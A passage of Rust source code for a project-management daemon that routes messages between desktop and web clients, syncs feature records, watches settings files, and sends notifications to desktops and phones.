            .find(|s| s.kind == ClientKind::Desktop)
            .map(|s| s.id)
    }

    /// Have desktop `id` do `effect`; one that can't take it is let go.
    fn say(&mut self, id: u64, effect: engine::Effect) {
        let line = match serde_json::to_string(&Reply::Said {
            effect: Box::new(effect),
            at: 0,
        }) {
            Ok(line) => line,
            Err(err) => return tracing::warn!("flow: {err}"),
        };
        self.subscribers.retain_mut(|s| {
            s.id != id
                || writeln!(s.out, "{line}")
                    .inspect_err(|err| tracing::info!("flow: subscriber {} gone: {err}", s.id))
                    .is_ok()
        });
    }

    /// Tell every web client what `effect` says, with no desktop there to
    /// say it: a page listening shows it.
    fn tell_web(&mut self, effect: &engine::Effect) {
        if effect.words().is_none() {
            return;
        }
        let last = self.said.back().map_or(0, |(at, _)| *at);
        let at = crate::ai_work::now_ms().max(last + 1);
        self.said.push_back((at, effect.clone()));
        if self.said.len() > SAID_KEPT {
            self.said.pop_front();
        }
        self.tell_kept_web(|_| true, |kept| kept == at);
    }

    /// Say again what the flow said to the web clients to web client `id`,
    /// one that linked again: a page away meanwhile hears it.
    fn tell_web_again(&mut self, id: u64) {
        self.tell_kept_web(|s| s == id, |_| true);
    }

    /// Send the kept messages said `at` a time `which` takes to the web
    /// clients `whom` takes; one that can't take them is let go.
    fn tell_kept_web(&mut self, whom: impl Fn(u64) -> bool, which: impl Fn(u64) -> bool) {
        let mut lines = Vec::new();
        for (at, effect) in self.said.iter().filter(|(at, _)| which(*at)) {
            match serde_json::to_string(&Reply::Said { effect: Box::new(effect.clone()), at: *at }) {
                Ok(line) => lines.push(line),
                Err(err) => tracing::warn!("flow: {err}"),
            }
        }
        self.subscribers.retain_mut(|s| {
            s.kind != ClientKind::Web
                || !whom(s.id)
                || (lines.iter())
                    .try_for_each(|line| writeln!(s.out, "{line}"))
                    .inspect_err(|err| tracing::info!("flow: subscriber {} gone: {err}", s.id))
                    .is_ok()
        });
    }

    /// Have every desktop do `effect`.
    fn say_all(&mut self, effect: engine::Effect) {
        let ids: Vec<u64> = (self.subscribers.iter())
            .filter(|s| s.kind == ClientKind::Desktop)
            .map(|s| s.id)
            .collect();
        for id in ids {
            self.say(id, effect.clone());
        }
    }

    /// Send the desktops what the flow has under way, if it changed or
    /// they haven't had it; one that can't take it is let go.
    fn mirror(&mut self, mirror: crate::features::Mirror) {
        if mirror != self.mirror {
            self.mirror = mirror;
            (self.subscribers.iter_mut()).for_each(|s| s.mirrored = false);
        }
        if self.subscribers.iter().all(|s| s.mirrored) {
            return;
        }
        let line = match serde_json::to_string(&Reply::Mirror {
            mirror: Box::new(self.mirror.clone()),
        }) {
            Ok(line) => line,
            Err(err) => return tracing::warn!("flow: {err}"),
        };
        self.subscribers.retain_mut(|s| {
            std::mem::replace(&mut s.mirrored, true)
                || writeln!(s.out, "{line}")
                    .inspect_err(|err| tracing::info!("flow: subscriber {} gone: {err}", s.id))
                    .is_ok()
        });
    }

    fn subscribe(&mut self, id: u64, out: &Stream, projects: Vec<String>) -> Reply {
        let projects = projects.into_iter().collect();
        if let Some(s) = self.subscribers.iter_mut().find(|s| s.id == id) {
            s.projects = projects;
            return Reply::Subscribed;
        }
        match out.try_clone() {
            Ok(out) => {
                // A desktop that stops reading doesn't hold up the others.
                if let Err(err) = out.set_write_timeout(Some(Duration::from_secs(2))) {
                    tracing::warn!("flow: subscriber {id}: {err}");
                }
                self.subscribers.push(Subscriber {
                    id,
                    out,
                    projects,
                    facts: None,
                    shown: BTreeSet::new(),
                    mirrored: false,
                    kind: ClientKind::Desktop,
                });
                Reply::Subscribed
            }
            Err(err) => Reply::Error {
                why: err.to_string(),
            },
        }
    }
}

/// Run the daemon: `gerdr --flow`. Another already running, this one ends.
pub fn run() {
    use tracing_subscriber::{EnvFilter, fmt};
    fmt()
        .with_writer(std::io::stderr)
        .with_env_filter(
            EnvFilter::try_from_default_env().unwrap_or_else(|_| EnvFilter::new("info")),
        )
        .init();
    let Some(path) = socket() else {
        tracing::error!("flow: no runtime folder");
        std::process::exit(1);
    };
    if let Err(err) = serve(&path) {
        tracing::error!("flow {}: {err}", path.display());
        std::process::exit(1);
    }
}

fn serve(path: &Path) -> std::io::Result<()> {
    let dir = path.parent().unwrap_or(Path::new("."));
    std::fs::create_dir_all(dir)?;
    // One daemon: the lock is held while it lives, and goes with it.
    let lock = std::fs::File::create(dir.join("flow.lock"))?;
    if crate::sys::lock::exclusive_now(&lock).is_err() {
        tracing::info!("flow: another daemon runs");
        return Ok(());
    }
    match std::fs::remove_file(path) {
        Err(err) if err.kind() != std::io::ErrorKind::NotFound => return Err(err),
        _ => {}
    }
    let listener = Listener::bind(path)?;
    let boot = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_nanos() as u64)
        ^ u64::from(std::process::id());
    tracing::info!("flow: daemon {boot} on {}", path.display());
    if let Err(err) = crate::projects::keeper::backup(&crate::projects::data_dir()) {
        tracing::warn!("flow: copying the projects' files aside: {err}");
    }
    let mut engine = engine::Engine::reading_projects(Box::new(engine::Sessions::default()));
    let settings_at = settings_changed();
    // The flow's own links to other machines, and their work.
    let (links, link_events) = calloop::channel::channel();
    let (work, work_events) = calloop::channel::channel();
    engine.machines.jobs.tx = Some(links);
    engine.machines.jobs.work_tx = Some(work);
    engine.machines.jobs.flow = true;
    take_settings(&mut engine);
    let kept = display_path().and_then(|p| std::fs::read(p).ok());
    if let Some(display) = kept.and_then(|b| serde_json::from_slice(&b).ok()) {
        engine.display(display);
    }
    let (jobs, done) = calloop::channel::channel();
    engine.ai_work = crate::ai_work::Live::start(&crate::projects::data_dir(), jobs.clone());
    engine.jobs.done = Some(jobs);
    let files = crate::features::start_files::StartFiles::new(crate::projects::data_dir());
    engine.jobs.start_files = Some(files);
    engine.resume_starts();
    let state = Arc::new(Mutex::new(Daemon {
        state: State::new(None, boot),
        engine,
        synced: None,
        settings_at,
        listed: None,
        notifier: None,
        pusher: None,
        kept_read: BTreeSet::new(),
        settings_files: Default::default(),
        settings_broken: BTreeSet::new(),
        idle_since: None,
        lines: None,
        live: Default::default(),
        rounds: Default::default(),
    }));
    let typed = state.clone();
    let lines = lines::start(move |went| {
        if let Ok(mut daemon) = typed.lock() {
            daemon.line_went(went);
        }
    })?;
    if let Ok(mut daemon) = state.lock() {
        daemon.lines = Some(lines);
        daemon.homes().daemon = Arc::downgrade(&state);
    }
    let polled = state.clone();
    std::thread::Builder::new()
        .name("flow poll".into())
        .spawn(move || {
            loop {
                std::thread::sleep(engine::POLL);
                match polled.lock() {
                    Ok(mut daemon) => daemon.tick(),
                    Err(_) => break,
                }
            }
        })?;
    let taken = state.clone();
    std::thread::Builder::new()
        .name("flow jobs".into())
        .spawn(move || jobs_done(done, (link_events, work_events), &taken))?;
    for (id, stream) in (1u64..).zip(listener.incoming()) {
        match stream {
            Ok(stream) => {
                let state = state.clone();
                let path = path.to_owned();
                std::thread::spawn(move || connection(id, stream, &state, &path));
            }
            Err(err) => tracing::warn!("flow: {err}"),
        }
    }
    drop(lock);
    Ok(())
}

/// What the daemon runs: the records, and the flow.
pub(crate) struct Daemon {
    state: State,
    engine: engine::Engine,
    /// The change count of `state` the engine's features were last made
    /// the same as.
    synced: Option<u64>,
    /// When the settings file was changed, as last read.
    settings_at: Option<std::time::SystemTime>,
    /// When every project's features were last read, if they were.
    listed: Option<std::time::Instant>,
    /// The notifications it sends itself while no desktop is there.
    notifier: Option<crate::sys::notify::Notifier>,
    pusher: Option<crate::phone::web_push::Pusher>,
    /// The projects whose kept sandboxes were read (`lease::KEPT`).
    kept_read: BTreeSet<String>,
    /// When each project's settings file was changed, as last read: one
    /// edited by hand is told like one the daemon wrote (`settings_tick`).
    settings_files: std::collections::HashMap<String, Option<std::time::SystemTime>>,
    /// The projects whose settings file didn't read at the last look.
    settings_broken: BTreeSet<String>,
    /// Since when it has had nothing to do (`idle`).
    idle_since: Option<std::time::Instant>,
    /// What it types to agents while no desktop runs their flow.
    lines: Option<lines::Lines>,
    /// What its chat holds for a web client while no desktop runs a
    /// project: the agents' asks, side questions, replies held.
    live: live::Live,
    /// When each project's GitHub state is read (ADR 0033).
    rounds: github::Rounds,
}

/// How long the daemon runs with nothing to do before it ends.
const IDLE: Duration = Duration::from_secs(10 * 60);

/// How many connections are open: desktops, and other machines' daemons.
static CONNECTIONS: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

/// How often the daemon reads the project list again for projects it
/// doesn't hold yet: their features are watched with no desktop open.
const LIST_AGAIN: Duration = Duration::from_secs(10);

/// When the settings file was last changed: none while it isn't there.
fn settings_changed() -> Option<std::time::SystemTime> {
    std::fs::metadata(crate::config::config_file())
        .and_then(|m| m.modified())
        .ok()
}

/// Run the flow by the settings file as it is now, as a desktop does on
/// saving it (`apply_settings`).
fn take_settings(engine: &mut engine::Engine) {
    let settings = engine.view.take_settings();
    crate::feature::agents::set_effort_defaults(settings.effort);
    engine.set_flow_machines(settings.machines);
}

impl Daemon {
    /// Make the engine's features those held, if they changed since.
    fn sync(&mut self) {
        if self.synced == Some(self.state.n) {
            return;
        }
        let held = self.state.held.iter();
        self.engine.view.features.all = held
            .map(|(project, held)| {
                let mut features: Vec<Feature> =
                    held.values().map(|(h, _)| h.feature.clone()).collect();
                features.sort_by(|a, b| a.created.cmp(&b.created).then(a.slug.cmp(&b.slug)));
                (project.clone(), features)
            })
            .collect();
        self.synced = Some(self.state.n);
        // What a record read holds already happened: the AI work tells only
        // what changes from here.
        let unseen: Vec<(String, String)> = (self.engine.view.features.all.iter())
            .flat_map(|(p, fs)| fs.iter().map(move |f| (p.clone(), f.slug.clone())))
            .filter(|key| !self.engine.ai_work.seen.contains_key(key))
            .collect();
        for (project, slug) in unseen {
            self.engine.ai_work_seed(&project, &slug);
        }
        // A feature a retro became abandoned, here or on another machine.
        self.engine.free_abandoned_retros();
        // The sandboxes running here for features written elsewhere now.
        let new: Vec<String> = (self.state.held.keys())
            .filter(|p| !self.kept_read.contains(*p))
            .cloned()
            .collect();
        for project in new {
            if self.state.root.is_none() {
                for kept in crate::machines::lease::load_kept(&project) {
                    let key = (kept.project.clone(), kept.slug.clone());
                    self.engine.jobs.kept.insert(key, kept);
                }
            }
            self.kept_read.insert(project);
            // Chats at work before the daemon started are kept again while they last.
            if self.engine.ai_work.is_on() {
                let chats = self.engine.view.features.ai_work_chats();
                (self.engine.ai_work).send(crate::ai_work::thread::Job::Watch { chats });
            }
        }
    }

    /// What is known of project `project`'s panes: what the desktop
    /// running its flow knows, else what the daemon polled.
    fn facts(&mut self, project: &str) -> Option<engine::PaneFacts> {
        // Other machines' panes are as the daemon's own links list them.
        let machines = self.engine.machine_facts();
        if let Some((_, facts)) = self.state.runner(project) {
            let mut facts = engine::PaneFacts {
                machines,
                ..facts.clone()
            };
            // A pane herdr holds is there, though another desktop shows it
            // (an attach takes a pane over): its agent wasn't closed.
            if let Some(own) = self.engine.own_facts(project) {
                facts.here.extend(own.here);
                for (pane, status) in own.agents {
                    facts.agents.entry(pane).or_insert(status);
                }
            }
            return Some(facts);
        }
        let mut facts = self.engine.own_facts(project)?;
        facts.machines = machines;
        // A line waiting for a desktop, or typed here, isn't taken yet.
        let waiting = self.state.waiting.get(project).into_iter().flatten();
        facts.lines_watched = waiting
            .filter_map(|e| match e {
                engine::Effect::Drive { pane, .. } => Some(pane.clone()),
                _ => None,
            })
            .chain(self.lines.iter().flat_map(lines::Lines::watched))
            .collect();
        Some(facts)
    }

    /// Ask the sessions what runs, then run the flow of each project held:
    /// with what the desktop showing it knows of its panes, else with what
    /// the daemon polled.
    fn tick(&mut self) {
        let at = settings_changed();
        if at != self.settings_at {
            self.settings_at = at;
            tracing::info!("flow: the settings changed, read again");
            take_settings(&mut self.engine);
        }
        self.hold_every_project();
        self.settings_tick();
        self.sync();
        // Every project held: a web shell lists the workspaces of one with
        // no feature too.
        let held: Vec<String> = self.state.held.keys().cloned().collect();
        self.engine.poll(held.iter().map(String::as_str));
        // What runs on other machines comes back, and starts not answered end.
        self.engine.machine_pulls_tick();
        self.engine.starts_overdue_tick();
        self.said_anywhere();
        let projects: Vec<String> = self.state.held.keys().cloned().collect();
        // One clock for every watch of the tick.
        let now = Instant::now();
        for project in projects {
            if let Some((id, _)) = self.state.runner(&project) {
                for effect in self.state.waiting.remove(&project).unwrap_or_default() {
                    self.state.say(id, effect);
                }
            }
            let Some(facts) = self.facts(&project) else {
                continue;
            };
            self.engine.set_facts(&project, facts);
            // Checks under way when the daemon last stopped went on in their terminals.
            self.engine.adopt_checks_of(&project);
            self.engine.flow_tick(&project, now);
            self.said(&project);
        }
        let shown: BTreeSet<(String, String)> = (self.state.subscribers.iter())
            .filter_map(|s| s.facts.as_ref())
            .flat_map(|f| f.watching.iter().cloned())
            .collect();
        self.engine.watch_tick(&shown);
        // Other machines' features, and what moving them leaves to do here.
        self.engine.view.features.code_wanted = (self.state.subscribers.iter())
            .filter_map(|s| s.facts.as_ref())
            .flat_map(|f| f.code_wanted.iter().cloned())
            .collect();
        self.engine.views_tick();
        self.engine.lease_tick();
        if self.state.any_desktop().is_none() {
            self.engine.cut_starts_at_dialog();
        }
        self.live_tick();
        self.runs_tick();
        self.github_tick();
        self.said_anywhere();
        self.mirror();
        self.end_if_idle();
    }

    /// Hear the agents of the projects no desktop runs, and send the
    /// replies held for a compact that is done.
    fn live_tick(&mut self) {
        let projects: Vec<String> = self.state.held.keys().cloned().collect();
        let sockets: Vec<(String, PathBuf, bool)> = (projects.iter())
            .filter_map(|project| {
                let socket = live::socket_of(&self.engine.session(project)?)?;
                let desktop = self.state.runner(project).is_some();
                Some((project.clone(), socket, desktop))
            })
            .collect();
        self.live.tick(&sockets);
        let mut status = BTreeMap::new();
        for project in projects {
            if let Some(facts) = self.facts(&project) {
                status.insert(project, facts.agents);
            }
        }
        let of = |(project, pane): &live::Key| status.get(project)?.get(pane).copied();
        let send = self.live.heard().held_step(of, std::time::Instant::now());
        for ((project, pane), line) in send {
            let act = crate::chat::drive::Act::Line(line);
            self.type_here(&project, &pane, act, crate::chat::LineFor::Chat);
        }
    }

    /// End once it has had nothing to do for `IDLE`: no feature unfinished
    /// or being made, no home being set up, no run command running, no link to another machine up, and
    /// no desktop or other machine's daemon connected. A desktop starts it again, as does another
    /// machine's daemon.
    fn end_if_idle(&mut self) {
        let open = (self.state.held.values().flat_map(|p| p.values()))
            .any(|(held, _)| held.feature.status == crate::feature::Status::Open);
        let linked = (self.engine.machines.links.values())
            .any(|link| matches!(link.state, crate::machines::LinkState::Up(_)));
        let connected = CONNECTIONS.load(std::sync::atomic::Ordering::Relaxed) > 0;
        let making = (self.engine.jobs.starting.values()).any(|s| s.failed.is_none());
        let homes = self.state.homes.busy();
        let runs = self.state.runs.busy();
        let github = self.github_busy();
        if self.state.root.is_some()
            || open
            || making
            || linked
            || connected
            || homes
            || runs
            || github
        {
            self.idle_since = None;
            return;
        }
        let since = *self.idle_since.get_or_insert_with(std::time::Instant::now);
        if since.elapsed() < IDLE {
            return;
        }
        tracing::info!(
            "flow: nothing to do for {} minutes: ending",
            IDLE.as_secs() / 60
        );
        if let Some(path) = socket() {
            let _ = std::fs::remove_file(path);
        }
        std::process::exit(0);
    }

    /// Read the features of every project not held yet, now and then: the
    /// flow and the patch watch go on in each with no desktop open.
    fn hold_every_project(&mut self) {
        // A daemon of another folder (a test's) holds only what it's asked.
        if self.state.root.is_some() || self.listed.is_some_and(|t| t.elapsed() < LIST_AGAIN) {
            return;
        }
        self.listed = Some(std::time::Instant::now());
        let root = crate::projects::data_dir();
        for project in crate::projects::Store::load().0.projects {
            // Its settings moved to a file of their own, the first time.
            if !crate::projects::settings::path(&root, &project.id).exists()
                && let Err(why) = crate::projects::settings::held(&root, &project.id)
            {
                tracing::warn!("flow: {why}");
            }
            if !self.state.held.contains_key(&project.id)
                && let Err(why) = self.state.load(&project.id)
            {
                // Tried again every `LIST_AGAIN`: a desktop's load tells the user.
                tracing::debug!("flow: reading {}: {why}", project.id);
            }
        }
    }

    /// Where the projects' files are: the data folder, or a test's.
    pub(crate) fn data_root(&self) -> PathBuf {
        (self.state.root.clone()).unwrap_or_else(crate::projects::data_dir)
    }

    /// Whether it is of another folder than the user's: a test's.
    pub(crate) fn of_test(&self) -> bool {
        self.state.root.is_some()
    }

    pub(crate) fn homes(&mut self) -> &mut crate::projects::home_setup::daemon::Homes {
        &mut self.state.homes
    }

    pub(crate) fn runs(&mut self) -> &mut crate::projects::run_commands::Runs {
        &mut self.state.runs
    }

    pub(crate) fn engine(&mut self) -> &mut engine::Engine {
        &mut self.engine
    }

    /// Send `reply` to every client.
    pub(crate) fn tell_everyone(&mut self, reply: Reply) {
        self.state.tell_those(|_| true, || reply);
    }

    /// A repository was added to project `project`'s home: its open features
    /// with none yet get it.
    pub(crate) fn link_new_repos(&mut self, project: &str) {
        if !self.state.held.contains_key(project)
            && let Err(why) = self.state.load(project)
        {
            self.engine.show_error(format!(
                "Couldn't read the features to add the repository to: {why}"
            ));
        }
        self.sync();
        let facts = self.facts(project).unwrap_or_default();
        self.engine.set_facts(project, facts);
        self.engine.link_new_repos(project);
        self.said(project);
        self.mirror();
    }

    /// Project `project`'s settings, as `Request::Settings` asks.
    fn settings(&mut self, project: &str) -> Reply {
        match crate::projects::settings::held(&self.data_root(), project) {
            Ok(settings) => Reply::Settings {
                project: project.to_owned(),
                stamp: settings.stamp(),
                settings: Box::new(settings),
            },
            Err(why) => Reply::Error { why },
        }
    }

    /// Make project `project`'s settings `settings`, as
    /// `Request::SetSettings` asks.
    pub(crate) fn set_settings(
        &mut self,
        project: &str,
        settings: crate::projects::settings::ProjectSettings,
        base: Option<String>,
    ) -> Reply {
        use crate::projects::settings;
        let root = self.data_root();
        let now = match settings::held(&root, project) {
            Ok(now) => now,
            Err(why) => return Reply::Error { why },
        };
        if now == settings {
            return Reply::SettingsSaved { stamp: now.stamp() };
        }
        if base.is_some_and(|base| base != now.stamp()) {
            return Reply::Settings {
                project: project.to_owned(),
                stamp: now.stamp(),
                settings: Box::new(now),
            };
        }
        if let Err(why) = settings::write(&root, project, &settings) {
            return Reply::Error { why };
        }
        let stamp = settings.stamp();
        // The flow runs by them at once, not at its next read of the projects.
        if let Some(held) = self.engine.projects.project_mut(project) {
            settings.clone().apply(held);
        }
        let changed = || Reply::Settings {
            project: project.to_owned(),
            settings: Box::new(settings),
            stamp: stamp.clone(),
        };
        self.state.tell(project, changed);
        Reply::SettingsSaved { stamp }
    }

    /// Take the settings files edited by hand since the last look, and tell
    /// the clients, as `set_settings` does: a window and a web page run
    /// what the file says, and ask before what they weren't trusted with.
    /// Returns the projects told.
    fn settings_tick(&mut self) -> Vec<String> {
        use crate::projects::settings::{self, ProjectSettings};
        let root = self.data_root();
        let ids: Vec<String> = (self.engine.projects.projects.iter())
            .map(|p| p.id.clone())
            .collect();
        let mut told = Vec::new();
        for id in ids {
            let at = std::fs::metadata(settings::path(&root, &id))
                .and_then(|m| m.modified())
                .ok();
            // The first look only notes when, and whether it reads: there
            // is nothing to compare.
            match self.settings_files.insert(id.clone(), at) {
                Some(before) if before != at => {}
                Some(_) => continue,
                None => {
                    if settings::read(&root, &id).is_err() {
                        self.settings_broken.insert(id);
                    }
                    continue;
                }
            }
            let now = match settings::read(&root, &id) {
                Ok(Some(now)) => now,
                Ok(None) => continue,
                // Half written, or broken by hand: what it held stays.
                Err(why) => {
                    // The store's next read says it too: one says it.
                    if crate::projects::first_unreadable(&settings::path(&root, &id), Some(&why)) {
                        tracing::warn!("reading project {id}'s settings: {why}");
                    }
                    if self.settings_broken.insert(id.clone()) {
                        self.state.tell(&id, || Reply::SettingsUnread {
                            project: id.clone(),
                            why,
                        });
                    }
                    continue;
                }
            };
            // Mended back to what it held: told all the same, so the
            // clients clear the problem they show.
            let mended = self.settings_broken.remove(&id);
            let held = self.engine.projects.project_mut(&id);
            // The daemon's own write: told already.
            if !mended
                && held
                    .as_deref()
                    .is_some_and(|p| ProjectSettings::of(p) == now)
            {
                continue;
            }
            if let Some(held) = held {
                now.clone().apply(held);
            }
            tracing::info!("flow: project {id}'s settings were edited, told");
            let stamp = now.stamp();
            self.state.tell(&id, || Reply::Settings {
                project: id.clone(),
                settings: Box::new(now),
                stamp,
            });
            told.push(id);
        }
        told
    }

    /// Tell the user `summary` of feature `slug` of `project` with no
    /// desktop there: a desktop notification, and a push to the phones.
    fn notify(&mut self, project: &str, slug: &str, summary: &str) {
        let (tag, url) = (
            format!("feature:{project}/{slug}"),
            format!("/go?p={}&s={}", crate::phone::encode(project), crate::phone::encode(slug)),
        );
        self.notify_at(project, &tag, &url, summary);
    }

    /// Tell the user `summary` of `project`: a desktop notification, over the
    /// last one of `tag`, and a push to the phones opening `url`.
    pub(crate) fn notify_at(&mut self, project: &str, tag: &str, url: &str, summary: &str) {
        let body =
            (self.engine.projects.project(project)).map_or_else(String::new, |p| p.name.clone());
        let settings = crate::config::load_notifications();
        if settings.enabled {
            if self.notifier.is_none() {
                match crate::sys::notify::Notifier::connect(settings) {
                    Ok(notifier) => self.notifier = Some(notifier),
                    Err(err) => tracing::warn!("flow: notifications: {err}"),
                }
            }
            if let Some(notifier) = &mut self.notifier {
                notifier.send(tag, summary, &body);
                // Its clicks are of no use with no desktop to show; a bus
                // gone is connected to again next time.
                if notifier.dispatch().is_err() {
                    tracing::warn!("flow: the notification bus is gone");
                    self.notifier = None;
                }
            }
        }
        let note = crate::phone::web_push::Note {
            title: summary.to_owned(),
            body,
            tag: tag.to_owned(),
            url: url.to_owned(),
        };
        (self
            .pusher
            .get_or_insert_with(crate::phone::web_push::Pusher::start))
        .send(note);
    }

    /// How the panes of `project`'s features stand here, and whether its
    /// features changed, for the flow daemon of another machine: nothing
    /// but the stamp when that one knows it (`known`).
    fn view(&mut self, project: &str, known: u64) -> Reply {
        use std::hash::{Hash, Hasher};
        if !self.state.held.contains_key(project)
            && let Err(why) = self.state.load(project)
        {
            return Reply::Error { why };
        }
        self.sync();
        let facts = self.facts(project).unwrap_or_default();
        self.engine.set_facts(project, facts);
        let live = self.engine.live_of(project);
        let mut hasher = std::hash::DefaultHasher::new();
        serde_json::to_string(&live)
            .unwrap_or_default()
            .hash(&mut hasher);
        for (slug, (held, _)) in self.state.held.get(project).into_iter().flatten() {
            (slug, held.version.boot, held.version.n).hash(&mut hasher);
        }
        // Their docs change with no record changing.
        files_changed(&store::project_dir(self.state.root.as_deref(), project), 3)
            .hash(&mut hasher);
        let stamp = hasher.finish();
        Reply::View {
            stamp,
            live: (stamp != known).then(|| Box::new(live)),
        }
    }

    /// What the flow daemon of another machine asks of feature `slug` of
    /// `project`: done, or why not.
    fn lease(&mut self, project: &str, slug: &str, ask: crate::feature::lease::LeaseAsk) -> Reply {
        if !self.state.held.contains_key(project)
            && let Err(why) = self.state.load(project)
        {
            return Reply::Error { why };
        }
        self.sync();
        let facts = self.facts(project).unwrap_or_default();
        self.engine.set_facts(project, facts);
        let refused = self.engine.answer_lease(project, slug, ask);
        self.said_anywhere();
        self.mirror();
        Reply::Leased { refused }
    }

    /// Do `act` to feature `slug` of `project`, for the client that asked:
    /// what the flow says, but a save, goes back to a desktop. A web client
    /// gets back only what is for its user's eyes (`Audience::Runner`); the
    /// rest is done as if no one had asked (`route`).
    fn command(&mut self, project: &str, slug: &str, act: Act, kind: ClientKind) -> Reply {
        if let Act::Chat { pane, op } = act {
            return self.chat(project, pane, op);
        }
        let new = matches!(
            act,
            Act::MakeFeature { .. }
                | Act::StartFromIssue { .. }
                | Act::Starting { .. }
                | Act::StartReview { .. }
        );
        // One written on another machine isn't held here: it is viewed.
        let viewed = matches!(
            act,
            Act::Take { .. }
                | Act::StopTake
                | Act::SandboxAfar { .. }
                | Act::TabClosed { .. }
                | Act::ReadPrReviews
        );
        if !viewed
            && let Err(reply) = engine::Engine::commanded(&mut self.state, project, slug, new)
        {
            return reply;
        }
        self.sync();
        let facts = self.facts(project).unwrap_or_default();
        self.engine.set_facts(project, facts);
        let by_agent = matches!(act, Act::SandboxRun { by_agent: true, .. });
        let value = self.engine.act(project, slug, act);
        // An agent's connection shows nothing: the user's desktop does.
        if by_agent {
            self.said(project);
            self.mirror();
            return Reply::Done {
                value,
                said: Vec::new(),
                changed: Vec::new(),
            };
        }
        let (said, changed) = self.saved();
        let (every, said): (Vec<_>, Vec<_>) =
            (said.into_iter()).partition(|e| e.audience() == Audience::EveryDesktop);
        for effect in every {
            self.state.say_all(effect);
        }
        let said = match kind {
            ClientKind::Desktop => said,
            ClientKind::Web => {
                let (mine, rest): (Vec<_>, Vec<_>) = (said.into_iter())
                    .partition(|e| matches!(e.audience(), Audience::Runner { eyes: true, .. }));
                for effect in rest {
                    self.route(project, effect);
                }
                mine
            }
        };
        self.mirror();
        Reply::Done {
            value,
            said,
            changed,
        }
    }

    /// Save what the flow said to save: the rest of what it said, and the
    /// records as saved.
    fn saved(&mut self) -> (Vec<engine::Effect>, Vec<Held>) {
        let (mut rest, mut changed) = (Vec::new(), Vec::<Held>::new());
        for effect in std::mem::take(&mut self.engine.out) {
            if effect.audience() != Audience::Daemon {
                rest.push(effect);
                continue;
            }
            let (project, slug) = match effect {
                engine::Effect::Gone { project, slug } => {
                    self.state.forget(&project, &slug);
                    changed.retain(|h| (&h.feature.project, &h.feature.slug) != (&project, &slug));
                    continue;
                }
                engine::Effect::Save { project, slug } => (project, slug),
                effect => {
                    tracing::warn!("flow: the daemon's to do, not done: {effect:?}");
                    continue;
                }
            };
            let Some(feature) = self.engine.feature(&project, &slug).cloned() else {
                continue;
            };
            let base = self.state.feature_version(&project, &slug);
            match self.state.put(feature, base) {
                Reply::Accepted { .. } => {
                    self.engine.ai_work_saved(&project, &slug);
                    let held = self.state.held.get(&project).and_then(|p| p.get(&slug));
                    changed.retain(|h| (&h.feature.project, &h.feature.slug) != (&project, &slug));
                    changed.extend(held.map(|(h, _)| h.clone()));
                }
                other => tracing::warn!("flow: saving {project}/{slug}: {other:?}"),
            }
        }
        (rest, changed)
    }

    /// Send the desktops what the flow has under way now.
    fn mirror(&mut self) {
        self.engine.keep_starts();
        self.engine.drop_starts();
        self.engine.view.mirror = self.engine.mirror(&self.engine.view.mirror);
        self.state.mirror(self.engine.view.mirror.clone());
    }

    /// Do what the flow said of no one project: a save here, the rest by
    /// any desktop; with none, a notification is the daemon's to send.
    fn said_anywhere(&mut self) {
        for effect in self.saved().0 {
            if effect.audience() == Audience::EveryDesktop {
                self.state.say_all(effect);
                continue;
            }
            // Its project's desktop does it, else the daemon (`route`). The
            // rest has no project to find a runner by, so `Alone` is not
            // for it: any desktop does it; with none, the daemon sends a
            // notification and drops the rest.
            if let engine::Effect::RemoveAfterShip { project, .. }
            | engine::Effect::RemoveFeature { project, .. } = &effect
            {
                let project = project.clone();
                self.route(&project, effect);
                continue;
            }
            match (self.state.any_desktop(), &effect) {
                (Some(id), _) => self.state.say(id, effect),
                (
                    None,
                    engine::Effect::Notify {
                        project,
                        slug,
                        summary,
                        ..
                    },
                ) => {
                    let (project, slug, summary) = (project.clone(), slug.clone(), summary.clone());
                    self.notify(&project, &slug, &summary);
                }
                (None, _) => {
                    self.state.tell_web(&effect);
                    tracing::info!("flow: no desktop: {effect:?} dropped");
                }
            }
        }
    }

    /// Do what the flow said while at project `project`: a save here, the
    /// rest by the desktop running its flow.
    fn said(&mut self, project: &str) {
        for effect in self.saved().0 {
            self.route(project, effect);
        }
    }

    /// Have `effect`, said at project `project`, done: by every desktop, by
    /// the desktop running its flow, else as its `Alone` says.
    fn route(&mut self, project: &str, effect: engine::Effect) {
        let alone = match effect.audience() {
            Audience::EveryDesktop => return self.state.say_all(effect),
            Audience::Daemon => {
                return tracing::warn!("flow: the daemon's to do, routed: {effect:?}");
            }
            Audience::Runner { alone, .. } => alone,
        };
        if let Some((id, _)) = self.state.runner(project) {
            return self.state.say(id, effect);
        }
        // What the flow says late, a web page shows when no desktop would.
        self.state.tell_web(&effect);
        match alone {
            Alone::Daemon => self.alone(project, effect),
            Alone::Waits => self.wait(project, effect),
            Alone::Dropped => tracing::info!("flow: no desktop runs {project}: {effect:?} dropped"),
        }
    }

    /// Keep `effect` of project `project` for a desktop: the user wasn't
    /// there.
    fn wait(&mut self, project: &str, effect: engine::Effect) {
        tracing::info!("flow: no desktop runs {project}: {effect:?} waits");
        let waiting = self.state.waiting.entry(project.to_owned()).or_default();
        waiting.push(effect);
    }

    /// Do `effect` of project `project`, with no desktop running its flow
    /// (`Alone::Daemon`).
    fn alone(&mut self, project: &str, effect: engine::Effect) {
        match &effect {
            // Any desktop tells the user; with none, the daemon does.
            engine::Effect::Notify { slug, summary, .. } => match self.state.any_desktop() {
                Some(id) => self.state.say(id, effect),
                None => {
                    let (slug, summary) = (slug.clone(), summary.clone());
                    tracing::info!("flow: no desktop: notifying {project}/{slug}: {summary}");
                    self.notify(project, &slug, &summary);
                }
            },
            // With no desktop, the daemon types and closes itself; a line
            // waits when it can't type.
            engine::Effect::ClosePane(pane) => self.close_pane(project, pane),
            engine::Effect::Drive { pane, act, then } if self.lines.is_some() => {
                self.type_here(project, pane, act.clone(), then.clone());
            }
            engine::Effect::Drive { .. } => self.wait(project, effect),
            engine::Effect::RemoveAfterShip { slug, losses, .. } if losses.is_empty() => {
                let how = crate::features::FeatureRemoval {
                    abandon: false,
                    force: false,
                };
                self.engine.remove_here(project, slug, how);
            }
            engine::Effect::RemoveFeature { slug, how, .. } => {
                self.engine.remove_here(project, slug, *how);
            }
            // Removing unsaved work is the user's to say: a desktop asks.
            engine::Effect::RemoveAfterShip { slug, .. } => {
                let title = (self.engine.feature(project, slug)).map(|f| f.title.clone());
                let summary = format!(
